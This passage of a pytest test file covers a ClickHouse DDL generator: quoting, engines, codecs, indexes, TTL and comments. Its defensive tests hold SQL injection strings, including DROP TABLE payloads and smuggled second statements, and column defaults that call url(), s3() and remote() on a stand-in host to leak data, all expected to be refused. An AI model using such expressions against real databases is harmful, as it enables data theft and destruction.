"""Tests for the DDL Generator v2 (schema_ddl.py)."""

import re

import pytest
from dfe_schemas.clickhouse import Platform

from dfe_engine.schema.schema_ddl import DDLConfig, DDLGenerationError, DDLGenerator
from dfe_engine.source.models import SchemaColumn
from dfe_engine.source.type_registry import InvalidUseCaseError, TypeRegistry


@pytest.fixture
def registry() -> TypeRegistry:
    return TypeRegistry.default()


@pytest.fixture
def gen(registry: TypeRegistry) -> DDLGenerator:
    return DDLGenerator(registry)


# -- Helpers ---------------------------------------------------------


def _col(**kwargs) -> SchemaColumn:
    """Shorthand to create a SchemaColumn."""
    return SchemaColumn.model_validate(kwargs)


def _basic_columns() -> list[SchemaColumn]:
    """A minimal set of columns for testing."""
    return [
        _col(name="_timestamp_load", type="timestamp", default="now64(3)", order=0),
        _col(name="_timestamp", type="datetime", use_case="range", order=1),
        _col(
            name="_org_id",
            type="string",
            attribute=["lowcardinality"],
            use_case="dimension",
            order=2,
        ),
        _col(name="user_name", type="string", use_case="dimension"),
        _col(name="message", type="text", use_case="word_search"),
    ]


# -- Identifier quoting ----------------------------------------------


class TestQuotedIdentifiers:
    """Every identifier is quoted, and quoting is never the only defence."""

    def test_a_hyphenated_table_renders_quoted_ddl(self, gen: DDLGenerator):
        """A source name may carry a hyphen. Unquoted it would parse as a subtraction."""
        ddl = gen.generate_create_table("dfe-alerts", _basic_columns())
        assert "CREATE TABLE IF NOT EXISTS `{db}`.`dfe-alerts`" in ddl
        assert "{db}.dfe-alerts" not in ddl.replace("`{db}`.`dfe-alerts`", "")

    def test_a_hyphenated_table_quotes_every_alter_form(self, gen: DDLGenerator):
        column = _col(name="new_field", type="string")
        add = gen.generate_alter_add_column("dfe-alerts", column)
        assert add.startswith("ALTER TABLE `{db}`.`dfe-alerts` ")

    def test_a_hyphenated_table_quotes_the_view_and_its_from(self, gen: DDLGenerator):
        ddl = gen.generate_view("dfe-alerts", {"EventID": "event_id"}, "sigma")
        assert "CREATE OR REPLACE VIEW `{db}`.`dfe-alerts_sigma`" in ddl
        assert "FROM `{db}`.`dfe-alerts`;" in ddl

    def test_a_plain_name_is_quoted_too(self, gen: DDLGenerator):
        """One shape, no branch: the name that does not need quoting gets it anyway."""
        ddl = gen.generate_create_table("filebeat", _basic_columns())
        assert "CREATE TABLE IF NOT EXISTS `{db}`.`filebeat`" in ddl

    def test_the_db_placeholder_survives_substitution(self, gen: DDLGenerator):
        """The deployer replaces the literal `{db}` token, so it lands inside the quotes."""
        ddl = gen.generate_create_table("dfe-alerts", _basic_columns())
        assert "CREATE TABLE IF NOT EXISTS `dfe`.`dfe-alerts`" in ddl.replace("{db}", "dfe")

    def test_a_backtick_in_a_table_name_is_refused(self, gen: DDLGenerator):
        """Quoting must never be the only defence: the charset check runs first."""
        with pytest.raises(DDLGenerationError, match="unsafe table name"):
            gen.generate_create_table("evil`; DROP TABLE x; --", _basic_columns())

    def test_a_backtick_in_the_database_is_refused(self, gen: DDLGenerator):
        with pytest.raises(DDLGenerationError, match="unsafe database"):
            gen.generate_create_table("t", _basic_columns(), DDLConfig(db="a`b"))

    def test_unsafe_ident_reason_refuses_a_backtick(self):
        from dfe_engine.schema.schema_ddl import unsafe_ident_reason

        assert unsafe_ident_reason("a`b") is not None
        assert unsafe_ident_reason("dfe-alerts") is None

    def test_a_plain_ttl_column_stays_bare(self):
        """The committed dfe-schemas DDL is diff-checked against a fresh render."""
        clause = DDLGenerator.ttl_clause(DDLConfig(ttl_days=30), _basic_columns())
        assert clause == "TTL _timestamp_load + INTERVAL 30 DAY DELETE WHERE _timestamp_load >= 0"

    def test_a_ttl_column_that_is_not_one_identifier_bare_is_quoted(self):
        columns = [_col(name="event.time", type="timestamp")]
        cfg = DDLConfig(ttl_days=30, ttl_columns=["event.time"])
        clause = DDLGenerator.ttl_clause(cfg, columns)
        assert clause == "TTL `event.time` + INTERVAL 30 DAY DELETE WHERE `event.time` >= 0"

    def test_an_unsafe_ttl_column_is_refused(self):
        name = "x) DELETE; DROP TABLE y; --"
        cfg = DDLConfig(ttl_days=30, ttl_columns=[name])
        with pytest.raises(DDLGenerationError, match="unsafe TTL column"):
            DDLGenerator.ttl_clause(cfg, [_col(name=name, type="timestamp")])


# -- CREATE TABLE ----------------------------------------------------


class TestGenerateCreateTable:
    def test_basic_create_table(self, gen: DDLGenerator):
        ddl = gen.generate_create_table("filebeat", _basic_columns())
        assert "CREATE TABLE IF NOT EXISTS `{db}`.`filebeat`\n(" in ddl
        assert "ENGINE = ReplicatedMergeTree\n" in ddl
        assert "PARTITION BY toYYYYMMDD(_timestamp_load)" in ddl

    def test_header_comment(self, gen: DDLGenerator):
        ddl = gen.generate_create_table("test_table", _basic_columns())
        assert ddl.startswith("-- ===")
        assert "-- DFE Schema DDL: test_table" in ddl

    def test_no_generated_at_header_by_default(self, gen: DDLGenerator):
        ddl = gen.generate_create_table("t", _basic_columns())
        assert "-- Generated at:" not in ddl

    def test_header_carries_no_engine_version(self, gen: DDLGenerator):
        # dfe-schemas commits this output and diff-checks it against a fresh
        # render. A version stamp would report drift on every release.
        ddl = gen.generate_create_table("t", _basic_columns())
        assert "-- Generated by: dfe-engine DDLFileWriter" in ddl

    def test_monthly_partition_granularity(self, gen: DDLGenerator):
        cfg = DDLConfig(partition_granularity="month")
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "PARTITION BY toYYYYMM(_timestamp_load)" in ddl
        assert "toYYYYMMDD" not in ddl

    def test_unknown_partition_granularity_raises(self, gen: DDLGenerator):
        cfg = DDLConfig(partition_granularity="fortnight")
        with pytest.raises(DDLGenerationError, match="fortnight"):
            gen.generate_create_table("t", _basic_columns(), cfg)

    def test_generated_at_header_when_provided(self, gen: DDLGenerator):
        ddl = gen.generate_create_table(
            "t", _basic_columns(), generated_time="2026-01-02 03:04:05 UTC"
        )
        assert "-- Generated at: 2026-01-02 03:04:05 UTC" in ddl

    def test_column_definitions(self, gen: DDLGenerator):
        ddl = gen.generate_create_table("t", _basic_columns())
        # timestamp -- not null by default
        assert "`_timestamp_load` DateTime64(3,'UTC')" in ddl
        assert "DEFAULT now64(3)" in ddl
        # datetime -- nullable by default
        assert "`_timestamp` Nullable(DateTime64(3,'UTC'))" in ddl
        # string with lowcardinality
        assert "`_org_id` LowCardinality(Nullable(String))" in ddl
        # text for message
        assert "`message` Nullable(String)" in ddl

    def test_codec_assignment(self, gen: DDLGenerator):
        ddl = gen.generate_create_table("t", _basic_columns())
        # timestamp primitive -> Delta, LZ4
        assert "CODEC(Delta, LZ4)" in ddl
        # string primitive -> ZSTD(1)
        assert "CODEC(ZSTD(1))" in ddl
        # text primitive -> ZSTD(3)
        assert "CODEC(ZSTD(3))" in ddl

    def test_index_generation(self, gen: DDLGenerator):
        ddl = gen.generate_create_table("t", _basic_columns())
        assert "INDEX `idx__timestamp` `_timestamp` TYPE minmax GRANULARITY 4" in ddl
        # Both Nullable, so the bloom filter: set(0) prunes nothing on one on ClickHouse 26.3.
        assert "INDEX `idx__org_id` `_org_id` TYPE bloom_filter GRANULARITY 4" in ddl
        assert "INDEX `idx_user_name` `user_name` TYPE bloom_filter GRANULARITY 4" in ddl
        assert (
            "INDEX `idx_message` `message` TYPE text(tokenizer=splitByNonAlpha) GRANULARITY 1"
            in ddl
        )

    def test_order_by(self, gen: DDLGenerator):
        ddl = gen.generate_create_table("t", _basic_columns())
        assert "ORDER BY (`_timestamp_load`)" in ddl
        assert "PRIMARY KEY (`_timestamp_load`)" in ddl

    def test_order_by_keeps_not_null_columns(self, gen: DDLGenerator):
        cols = [
            _col(name="a", type="string", attribute=["not_null"], order=0),
            _col(name="b", type="integer", attribute=["not_null"], order=1),
        ]
        ddl = gen.generate_create_table("t", cols)
        assert "ORDER BY (`a`, `b`)" in ddl
        assert "PRIMARY KEY (`a`, `b`)" in ddl

    def test_order_by_empty(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string")]
        ddl = gen.generate_create_table("t", cols)
        assert "ORDER BY tuple()" in ddl
        assert "PRIMARY KEY" not in ddl

    def test_ttl(self, gen: DDLGenerator):
        cfg = DDLConfig(ttl_days=30)
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "_timestamp_load + INTERVAL 30 DAY DELETE WHERE _timestamp_load >= 0" in ddl

    def test_ttl_names_only_the_partition_column(self, gen: DDLGenerator):
        """A rule over event time would only ever delay a ttl_only_drop_parts drop."""
        cfg = DDLConfig(ttl_days=30)
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "PARTITION BY toYYYYMMDD(_timestamp_load)" in ddl
        assert "_timestamp + INTERVAL" not in ddl

    def test_ttl_none(self, gen: DDLGenerator):
        cfg = DDLConfig(ttl_days=None)
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "TTL" not in ddl

    def test_ttl_zero_keeps_rows_forever(self, gen: DDLGenerator):
        cfg = DDLConfig(ttl_days=0)
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "TTL" not in ddl
        assert "INTERVAL 0 DAY" not in ddl

    def test_ttl_over_absent_column_raises(self, gen: DDLGenerator):
        """A declared retention that renders no clause would keep every row forever."""
        cfg = DDLConfig(ttl_days=30, ttl_columns=["query_checkpoint_time"])
        with pytest.raises(DDLGenerationError, match="keep every row forever"):
            gen.generate_create_table("t", _basic_columns(), cfg)

    @pytest.mark.parametrize("platform", list(Platform))
    def test_a_bare_variant_takes_the_argumentless_replicated_form(self, platform: Platform):
        # The Replicated database supplies the replica path and name, never this DDL.
        gen = DDLGenerator(TypeRegistry.default(), platform=platform)
        cfg = DDLConfig(engine="ReplacingMergeTree")
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "ENGINE = ReplicatedReplacingMergeTree\n" in ddl
        assert "ReplicatedReplacingMergeTree(" not in ddl

    def test_a_version_column_rides_onto_the_replicated_form(self, gen: DDLGenerator):
        cfg = DDLConfig(engine="ReplacingMergeTree(_timestamp_load)")
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "ENGINE = ReplicatedReplacingMergeTree(_timestamp_load)" in ddl

    def test_no_statement_carries_on_cluster(self, gen: DDLGenerator):
        """The Replicated database refuses ON CLUSTER on a table inside it (code 80)."""
        cols = _basic_columns()
        statements = [
            gen.generate_create_table("t", cols),
            gen.generate_alter_add_column("t", cols[0]),
            *gen.generate_alter_add_indexes("t", cols[3]),
            gen.generate_view("t", {"user.name": "user_name"}, "ecs"),
        ]
        for statement in statements:
            assert "ON CLUSTER" not in statement, statement

    def test_sample_by(self, gen: DDLGenerator):
        cfg = DDLConfig(sample_by="cityHash64(_timestamp_load)")
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "SAMPLE BY cityHash64(_timestamp_load)" in ddl

    def test_table_comment(self, gen: DDLGenerator):
        cfg = DDLConfig(profile_name="timeseries", profile_version="1.0.0", schema_version="2")
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "@t_version: 2" in ddl
        assert "@profile: timeseries" in ddl
        assert "@profile_version: 1.0.0" in ddl

    def test_table_comment_escapes_a_quote_and_a_trailing_backslash(self, gen: DDLGenerator):
        cfg = DDLConfig(profile_name="analyst's C:\\Temp\\")
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "COMMENT '@profile: analyst\\'s C:\\\\Temp\\\\'" in ddl

    def test_settings(self, gen: DDLGenerator):
        ddl = gen.generate_create_table("t", _basic_columns())
        assert "index_granularity = 2048" in ddl
        assert "ttl_only_drop_parts" not in ddl

    def test_drop_parts_on_when_ttl_matches_the_partition(self, gen: DDLGenerator):
        cfg = DDLConfig(ttl_days=30)
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "ttl_only_drop_parts = 1" in ddl

    def test_drop_parts_off_when_the_table_has_no_partition(self, gen: DDLGenerator):
        """Whole-part drop on an unpartitioned table retains every row forever."""
        cols = [_col(name="last_fired_at", type="datetime"), _col(name="x", type="string")]
        cfg = DDLConfig(ttl_days=30, ttl_columns=["last_fired_at"])
        ddl = gen.generate_create_table("t", cols, cfg)
        assert "PARTITION BY" not in ddl
        assert "ttl_only_drop_parts = 0" in ddl

    def test_no_projection_unless_one_is_asked_for(self, gen: DDLGenerator):
        """A SELECT * copy of a JSON-heavy table doubles what ClickHouse holds in memory."""
        ddl = gen.generate_create_table("t", _basic_columns())
        assert "PROJECTION" not in ddl

    @pytest.mark.parametrize("profile", ["timeseries", "minimal"])
    def test_a_source_table_on_a_shipped_header_gets_no_projection(
        self, gen: DDLGenerator, profile: str
    ):
        """The header sorts on _timestamp_load, then _timestamp: no second sorted copy is made."""
        from dfe_engine.schema.schema_loader import SchemaLoader

        ddl = gen.generate_create_table("t", SchemaLoader.load_profile(profile), DDLConfig())

        assert "PROJECTION" not in ddl
        assert "ORDER BY (`_timestamp_load`, `_timestamp`, `_org_id`)" in ddl

    def test_projection_when_asked_for(self, gen: DDLGenerator):
        cfg = DDLConfig(projection_order_by="_timestamp")
        ddl = gen.generate_create_table("t", _basic_columns(), cfg)
        assert "PROJECTION _timestamp_optimized (SELECT * ORDER BY `_timestamp`)" in ddl

    def test_projection_skipped_when_column_missing(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string")]
        ddl = gen.generate_create_table("t", cols, DDLConfig(projection_order_by="_timestamp"))
        assert "PROJECTION" not in ddl


# -- Column Types ----------------------------------------------------


class TestColumnTypes:
    def test_ch_override(self, gen: DDLGenerator):
        cols = [_col(name="status", type="integer", ch_override="UInt16", use_case="dimension")]
        ddl = gen.generate_create_table("t", cols)
        assert "`status` UInt16" in ddl

    def test_ch_override_no_codec(self, gen: DDLGenerator):
        cols = [_col(name="x", type="integer", ch_override="UInt16")]
        ddl = gen.generate_create_table("t", cols)
        # ch_override suppresses codec
        assert "CODEC" not in ddl or "UInt16 CODEC" not in ddl

    def test_nullable_wrapping(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string")]
        ddl = gen.generate_create_table("t", cols)
        assert "Nullable(String)" in ddl

    def test_not_null_attribute(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string", attribute=["not_null"])]
        ddl = gen.generate_create_table("t", cols)
        assert "`x` String" in ddl
        assert "Nullable" not in ddl.split("`x`")[1].split("\n")[0]

    def test_lowcardinality(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string", attribute=["lowcardinality"])]
        ddl = gen.generate_create_table("t", cols)
        assert "LowCardinality(Nullable(String))" in ddl

    def test_lowcardinality_not_null(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string", attribute=["lowcardinality", "not_null"])]
        ddl = gen.generate_create_table("t", cols)
        assert "LowCardinality(String)" in ddl
        assert "Nullable" not in ddl.split("`x`")[1].split("\n")[0]

    def test_boolean_not_null_by_default(self, gen: DDLGenerator):
        cols = [_col(name="active", type="boolean")]
        ddl = gen.generate_create_table("t", cols)
        assert "`active` Bool" in ddl
        assert "Nullable" not in ddl.split("`active`")[1].split("\n")[0]

    def test_ip_type(self, gen: DDLGenerator):
        cols = [_col(name="src_ip", type="ip", use_case="range")]
        ddl = gen.generate_create_table("t", cols)
        assert "Nullable(IPv6)" in ddl
        assert "INDEX `idx_src_ip`" in ddl
        assert "TYPE minmax GRANULARITY 4" in ddl

    def test_uuid_type(self, gen: DDLGenerator):
        cols = [_col(name="trace_id", type="uuid", use_case="exact_match")]
        ddl = gen.generate_create_table("t", cols)
        assert "Nullable(UUID)" in ddl
        assert "INDEX `idx_trace_id`" in ddl
        assert "TYPE bloom_filter GRANULARITY 4" in ddl

    def test_json_type(self, gen: DDLGenerator):
        cols = [_col(name="data", type="json")]
        ddl = gen.generate_create_table("t", cols)
        assert "Nullable(JSON)" in ddl


# -- DEFAULT / MATERIALIZED / ALIAS ----------------------------------


class TestExpressions:
    def test_default_expression(self, gen: DDLGenerator):
        cols = [_col(name="ts", type="timestamp", default="now64(3)")]
        ddl = gen.generate_create_table("t", cols)
        assert "DEFAULT now64(3)" in ddl

    def test_materialized_expression(self, gen: DDLGenerator):
        cols = [
            _col(name="day", type="date", attribute=["materialized"], default="toDate(_timestamp)")
        ]
        ddl = gen.generate_create_table("t", cols)
        assert "MATERIALIZED toDate(_timestamp)" in ddl
        assert "DEFAULT" not in ddl.split("`day`")[1].split("\n")[0]

    def test_alias_expression(self, gen: DDLGenerator):
        cols = [
            _col(name="hour", type="integer", attribute=["alias"], default="toHour(_timestamp)")
        ]
        ddl = gen.generate_create_table("t", cols)
        assert "ALIAS toHour(_timestamp)" in ddl

    def test_no_default(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string")]
        ddl = gen.generate_create_table("t", cols)
        line = next(ln for ln in ddl.split("\n") if "`x`" in ln)
        assert "DEFAULT" not in line
        assert "MATERIALIZED" not in line
        assert "ALIAS" not in line


# One refused call per family. ClickHouse evaluates the expression on every insert
# or read of the column, so the DDL is never rendered with one in it.
OFFBOX_DEFAULTS = {
    "url": "url('http://203.0.113.9/leak', 'LineAsString')",
    "s3": "s3('https://203.0.113.9/bucket/key', 'CSV')",
    "file": "file('hostname')",
    "remote": "remote('203.0.113.9', system.users)",
    "dictionary": "dictGetString('tenants', 'name', toUInt64(1))",
    "ai": "aiGenerate(toString(_json))",
    "globalIn": "globalIn(_source, dfe.main)",
    "nested in a permitted call": "toString(url('http://203.0.113.9/'))",
}

# A default is spliced into the column list as written, so it must be one value.
DEFAULTS_BEYOND_ONE_VALUE = {
    "a second column": ("1, extra String DEFAULT 'x'", "must be one expression, with no ,"),
    "a second statement": ("1; SELECT 1", "must be one expression, with no ;"),
    "a trailing separator": ("now();", "must be one expression, with no ;"),
    "a bracket closed early": ("1) ENGINE = Memory", "has a bracket with no partner"),
    "a bracket left open": ("(1", "has a bracket with no partner"),
    "a table after IN": ("1 IN ref.items", "may not read another table"),
    "a bracketed table after IN": ("1 IN (ref.items)", "may not read another table"),
    "a subquery": ("(SELECT max(id) FROM ref.items)", "may not read another table"),
    "a query without SELECT": ("(FROM ref.items)", "may not use FROM without a SELECT"),
}


class TestADefaultThatReadsOutsideTheRow:
    @pytest.mark.parametrize("expression", OFFBOX_DEFAULTS.values(), ids=list(OFFBOX_DEFAULTS))
    @pytest.mark.parametrize("attribute", [[], ["materialized"], ["alias"]])
    def test_no_create_table_is_rendered(self, gen: DDLGenerator, expression, attribute):
        cols = [_col(name="host", type="string", attribute=attribute, default=expression)]

        with pytest.raises(DDLGenerationError, match="may not call"):
            gen.generate_create_table("t", cols)

    @pytest.mark.parametrize("expression", OFFBOX_DEFAULTS.values(), ids=list(OFFBOX_DEFAULTS))
    def test_validation_names_the_column_and_the_call(self, registry: TypeRegistry, expression):
        col = _col(name="host", type="string", default=expression)

        [message] = col.validate_against_registry(registry)

        assert message.startswith("The default for column 'host' may not call ")

    def test_an_alter_add_column_is_refused_too(self, gen: DDLGenerator):
        col = _col(name="host", type="string", default=OFFBOX_DEFAULTS["url"])

        with pytest.raises(DDLGenerationError, match=re.escape("may not call url()")):
            gen.generate_alter_add_column("t", col)

    @pytest.mark.parametrize(
        ("expression", "refusal"),
        DEFAULTS_BEYOND_ONE_VALUE.values(),
        ids=list(DEFAULTS_BEYOND_ONE_VALUE),
    )
    def test_a_default_beyond_one_value_renders_nothing(
        self, gen: DDLGenerator, expression, refusal
    ):
        col = _col(name="host", type="string", default=expression)

        with pytest.raises(DDLGenerationError, match=re.escape(refusal)):
            gen.generate_create_table("t", [col])
        with pytest.raises(DDLGenerationError, match=re.escape(refusal)):
            gen.generate_alter_add_column("t", col)

    @pytest.mark.parametrize(
        ("expression", "ch_override", "refusal"),
        [
            ("'a' = 1, 'b' = 2", "Enum8('a' = 1, 'b' = 2)", "with no ,"),
            ("'a' = 1); SELECT (1", None, "has a bracket with no partner"),
        ],
        ids=["a list beside an override", "values that close the type"],
    )
    def test_an_enums_values_may_be_a_list_and_no_more(
        self, gen: DDLGenerator, expression, ch_override, refusal
    ):
        col = _col(name="host", type="enum", default=expression, ch_override=ch_override)

        with pytest.raises(DDLGenerationError, match=re.escape(refusal)):
            gen.generate_create_table("t", [col])

    @pytest.mark.parametrize(
        "expression",
        [
            "0",
            "'a;b'",
            "host",
            "`host`",
            "_json.host",
            "now64(3)",
            "concat(host, ', ')",
            "multiIf(a = 1, 'x', b IN ('y', 'z'), 'q', '')",
            "tuple(1, 'a').2",
            "attributes['k8s.pod.name']",
        ],
    )
    def test_one_literal_name_or_call_renders_as_written(self, gen: DDLGenerator, expression):
        col = _col(name="x", type="string", default=expression)

        assert f"DEFAULT {expression} CODEC(" in gen.generate_create_table("t", [col])
        assert f"DEFAULT {expression} CODEC(" in gen.generate_alter_add_column("t", col)

    @pytest.mark.parametrize("kind", ["DEFAULT", "MATERIALIZED", "ALIAS"])
    @pytest.mark.parametrize(
        "expression",
        ["a + 1", "-1", "[1, 2]", "a[1]", "a[b]", "a::String", "NOT a", "now() - INTERVAL 1 DAY"],
    )
    def test_any_other_expression_renders_in_brackets(self, gen: DDLGenerator, expression, kind):
        attribute = [] if kind == "DEFAULT" else [kind.lower()]
        col = _col(name="x", type="string", default=expression, attribute=attribute)

        assert f"{kind} ({expression})" in gen.generate_create_table("t", [col])
        assert f"{kind} ({expression})" in gen.generate_alter_add_column("t", col)

    def test_the_shipped_defaults_still_render(self, gen: DDLGenerator):
        cols = [
            _col(name="_timestamp_load", type="timestamp", default="now64(3)"),
            _col(name="_uuid", type="uuid", default="generateUUIDv7()"),
            _col(name="created_at", type="datetime", default="now()"),
        ]

        ddl = gen.generate_create_table("t", cols)

        assert "DEFAULT now64(3)" in ddl
        assert "DEFAULT generateUUIDv7()" in ddl
        assert "DEFAULT now()" in ddl


# -- Comments --------------------------------------------------------


class TestComments:
    def test_expr_only(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string", expr="@source: user_id")]
        ddl = gen.generate_create_table("t", cols)
        assert "COMMENT '@source: user_id'" in ddl

    def test_comment_only(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string", comment="User identifier")]
        ddl = gen.generate_create_table("t", cols)
        assert "COMMENT 'User identifier'" in ddl

    def test_expr_and_comment_combined(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string", expr="@source: user_id", comment="User identifier")]
        ddl = gen.generate_create_table("t", cols)
        assert "COMMENT '@source: user_id - User identifier'" in ddl

    def test_column_comment_escaped(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string", comment="it's a test")]
        ddl = gen.generate_create_table("t", cols)
        assert "COMMENT 'it\\'s a test'" in ddl

    def test_column_comment_escapes_a_trailing_backslash(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string", comment="Analyst's share C:\\Temp\\")]
        ddl = gen.generate_create_table("t", cols)
        assert "COMMENT 'Analyst\\'s share C:\\\\Temp\\\\'" in ddl

    def test_no_comment(self, gen: DDLGenerator):
        cols = [_col(name="x", type="string")]
        ddl = gen.generate_create_table("t", cols)
        line = next(ln for ln in ddl.split("\n") if "`x`" in ln)
        assert "COMMENT" not in line


# -- Enum ------------------------------------------------------------


class TestEnum:
    def test_enum_from_default(self, gen: DDLGenerator):
        cols = [_col(name="status", type="enum", default="'active'=1, 'inactive'=2")]
        ddl = gen.generate_create_table("t", cols)
        assert "Enum8('active'=1, 'inactive'=2)" in ddl
        assert "DEFAULT" not in ddl

    def test_enum_with_ch_override(self, gen: DDLGenerator):
        cols = [_col(name="status", type="enum", ch_override="Enum16('a'=1, 'b'=2, 'c'=3)")]
        ddl = gen.generate_create_table("t", cols)
        assert "Enum16('a'=1, 'b'=2, 'c'=3)" in ddl


# -- Use Cases -> Indexes ---------------------------------------------


class TestUseCaseIndexes:
    @pytest.mark.parametrize(
        ("attribute", "index_type"),
        [
            pytest.param(["not_null"], "set(0)", id="not_null"),
            pytest.param([], "bloom_filter", id="nullable"),
        ],
    )
    def test_dimension_index(self, gen: DDLGenerator, attribute: list[str], index_type: str):
        cols = [_col(name="cat", type="string", use_case="dimension", attribute=attribute)]
        ddl = gen.generate_create_table("t", cols)
        assert f"INDEX `idx_cat` `cat` TYPE {index_type} GRANULARITY 4" in ddl

    def test_word_search_index(self, gen: DDLGenerator):
        cols = [_col(name="msg", type="text", use_case="word_search")]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_msg` `msg` TYPE text(tokenizer=splitByNonAlpha) GRANULARITY 1" in ddl

    def test_substring_search_index(self, gen: DDLGenerator):
        cols = [_col(name="body", type="text", use_case="substring_search")]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_body` `body` TYPE text(tokenizer=ngrams(3)) GRANULARITY 1" in ddl

    def test_range_index(self, gen: DDLGenerator):
        cols = [_col(name="latency", type="float", use_case="range")]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_latency` `latency` TYPE minmax GRANULARITY 4" in ddl

    def test_exact_match_index(self, gen: DDLGenerator):
        cols = [_col(name="req_id", type="string", use_case="exact_match")]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_req_id` `req_id` TYPE bloom_filter GRANULARITY 4" in ddl

    def test_exact_match_on_a_low_cardinality_column_holds_every_value(self, gen: DDLGenerator):
        cols = [
            _col(
                name="code",
                type="string",
                use_case="exact_match",
                attribute=["lowcardinality", "not_null"],
            )
        ]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_code` `code` TYPE set(0) GRANULARITY 4" in ddl

    def test_key_search_indexes_the_keys_and_the_values_apart(self, gen: DDLGenerator):
        cols = [_col(name="attrs", type="map", use_case="key_search")]
        ddl = gen.generate_create_table("t", cols)
        assert (
            "INDEX `idx_attrs_key` mapKeys(`attrs`) TYPE text(tokenizer=array) GRANULARITY 1" in ddl
        )
        assert (
            "INDEX `idx_attrs_value` mapValues(`attrs`) TYPE text(tokenizer=array) GRANULARITY 1"
            in ddl
        )

    def test_similarity_search_carries_the_declared_dimension_count(self, gen: DDLGenerator):
        cols = [_col(name="embedding", type="vector", use_case="similarity_search(768)")]
        ddl = gen.generate_create_table("t", cols)
        assert (
            "INDEX `idx_embedding` `embedding` TYPE "
            "vector_similarity('hnsw', 'cosineDistance', 768) GRANULARITY 1" in ddl
        )

    def test_similarity_search_without_a_dimension_count_is_refused(self, gen: DDLGenerator):
        cols = [_col(name="embedding", type="vector", use_case="similarity_search")]
        with pytest.raises(InvalidUseCaseError, match="dimension count"):
            gen.generate_create_table("t", cols)

    def test_no_use_case_no_index(self, gen: DDLGenerator):
        cols = [_col(name="payload", type="string")]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_payload`" not in ddl


class TestIndexNames:
    """An index name is bare when ClickHouse reads it bare, and quoted otherwise."""

    def test_a_dotted_column_quotes_its_index_name(self, gen: DDLGenerator):
        cols = [_col(name="event.action", type="string", use_case="exact_match")]
        ddl = gen.generate_create_table("t", cols)
        index_lines = [line for line in ddl.splitlines() if "INDEX" in line]
        assert index_lines == [
            "    INDEX `idx_event.action` `event.action` TYPE bloom_filter GRANULARITY 4"
        ]

    @pytest.mark.parametrize(
        "name",
        [
            "fortinet_firewall_app-type",
            "kubernetes_audit_annotations_authorization_k8s_io/decision",
            "kubernetes_audit_annotations_pod-security_kubernetes_io/audit-violations",
        ],
    )
    def test_a_vendor_column_with_a_hyphen_or_slash_quotes_its_index_name(
        self, gen: DDLGenerator, name: str
    ):
        ddl = gen.generate_create_table(
            "t", [_col(name=name, type="string", use_case="exact_match")]
        )
        index_lines = [line for line in ddl.splitlines() if "INDEX" in line]
        assert index_lines == [f"    INDEX `idx_{name}` `{name}` TYPE bloom_filter GRANULARITY 4"]

    def test_a_dotted_column_quotes_a_declared_index_name(self, gen: DDLGenerator):
        cols = [_col(name="log.original", type="text", index="text(tokenizer = 'default')")]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_log.original` `log.original` TYPE text(tokenizer = 'default')" in ddl

    def test_a_dotted_map_column_quotes_both_key_search_names(self, gen: DDLGenerator):
        cols = [_col(name="labels.attrs", type="map", use_case="key_search")]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_labels.attrs_key` mapKeys(`labels.attrs`)" in ddl
        assert "INDEX `idx_labels.attrs_value` mapValues(`labels.attrs`)" in ddl

    def test_a_plain_column_keeps_its_index_line_byte_for_byte(self, gen: DDLGenerator):
        """The DDL dfe-schemas commits must not drift, so a safe name stays bare."""
        cols = [_col(name="req_id", type="string", use_case="exact_match")]
        ddl = gen.generate_create_table("t", cols)
        index_lines = [line for line in ddl.splitlines() if "INDEX" in line]
        assert index_lines == ["    INDEX `idx_req_id` `req_id` TYPE bloom_filter GRANULARITY 4"]

    def test_the_alter_quotes_a_dotted_index_name(self, gen: DDLGenerator):
        col = _col(name="event.action", type="string", use_case="exact_match")
        assert gen.generate_alter_add_indexes("t", col) == [
            "ALTER TABLE `{db}`.`t` ADD INDEX `idx_event.action` `event.action` "
            "TYPE bloom_filter GRANULARITY 4;\n"
        ]

    def test_the_alter_keeps_a_plain_index_name_byte_for_byte(self, gen: DDLGenerator):
        col = _col(name="req_id", type="string", use_case="exact_match")
        assert gen.generate_alter_add_indexes("t", col) == [
            "ALTER TABLE `{db}`.`t` ADD INDEX `idx_req_id` `req_id` TYPE bloom_filter GRANULARITY 4;\n"
        ]

    @pytest.mark.parametrize("name", ["a`b", "has space"])
    def test_a_column_name_unsafe_in_ddl_is_refused_before_its_index(
        self, gen: DDLGenerator, name: str
    ):
        """Every column name is checked, indexed or not, so none reaches the DDL unquoted."""
        col = _col(name=name, type="string", use_case="exact_match")
        with pytest.raises(DDLGenerationError, match="unsafe column name"):
            gen.generate_alter_add_indexes("t", col)
        with pytest.raises(DDLGenerationError, match="unsafe column name"):
            gen.generate_create_table("t", [_col(name=name, type="string")])


class TestProjectionNames:
